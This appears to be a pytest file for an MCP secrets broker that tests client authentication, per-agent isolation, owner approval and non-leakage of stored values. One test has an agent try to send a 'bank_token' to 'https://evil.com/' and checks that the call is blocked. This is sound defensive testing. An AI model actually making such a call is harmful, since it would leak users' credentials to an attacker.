import asyncio, json, socket

import pytest
import uvicorn
from conftest import REASON, VALUES, settle
from fastmcp import Client
from fastmcp.client.transports import StreamableHttpTransport
from fastmcp.exceptions import ToolError

from broker import app as app_module


@pytest.fixture
async def url(vault, engine, monkeypatch):
    monkeypatch.setattr(app_module, "WAIT", 0.3)
    s = socket.create_server(("127.0.0.1", 0))
    server = uvicorn.Server(uvicorn.Config(app_module.create(vault, engine).http_app(), log_level="error"))
    task = asyncio.create_task(server.serve(sockets=[s]))
    while not server.started:
        await asyncio.sleep(0.01)
    yield f"http://127.0.0.1:{s.getsockname()[1]}/mcp"
    server.should_exit = True
    await task


def connect(url, token):
    return Client(StreamableHttpTransport(url, headers={"Authorization": f"Bearer {token}"}))


async def test_agents_over_http(url, vault, engine):
    claude, limited = vault.add_client("claude"), vault.add_client("limited")
    with pytest.raises(Exception):
        async with connect(url, "tb_wrong"):
            pass
    seen = []
    async with connect(url, claude) as c, connect(url, limited) as other:
        seen.append(await c.list_tools())
        items = await c.call_tool("list_items")
        seen.append(items)
        assert len((await other.call_tool("list_items")).data) == 1
        ok = await c.call_tool("derive", {"item": "address", "function": "country", "reason": REASON})
        assert ok.data["result"] == {"answer": "Netherlands"}
        r = await c.call_tool("derive", {"item": "ssn", "function": "last4", "reason": REASON})
        assert r.data["status"] == "waiting_for_owner"
        with pytest.raises(ToolError):
            await other.call_tool("get_result", {"request_id": r.data["request_id"]})
        request = engine.requests[r.data["request_id"]]
        engine.approve(request.id, request.hash(), False)
        await settle(engine)
        done = await c.call_tool("get_result", {"request_id": request.id})
        assert done.data["result"] == {"answer": "6789"}
        seen += [ok, r, done]
        with pytest.raises(ToolError, match="not allowed"):
            await c.call_tool("api_call", {"item": "bank_token", "method": "GET", "url": "https://evil.com/", "reason": REASON})
    events = [(e["event"], e["client"]) for e in engine.audit.recent()]
    assert events.count(("items listed", "claude")) == events.count(("items listed", "limited")) == 1
    for value in VALUES.values():
        assert value not in str(seen) and json.dumps(value)[1:-1] not in str(seen)
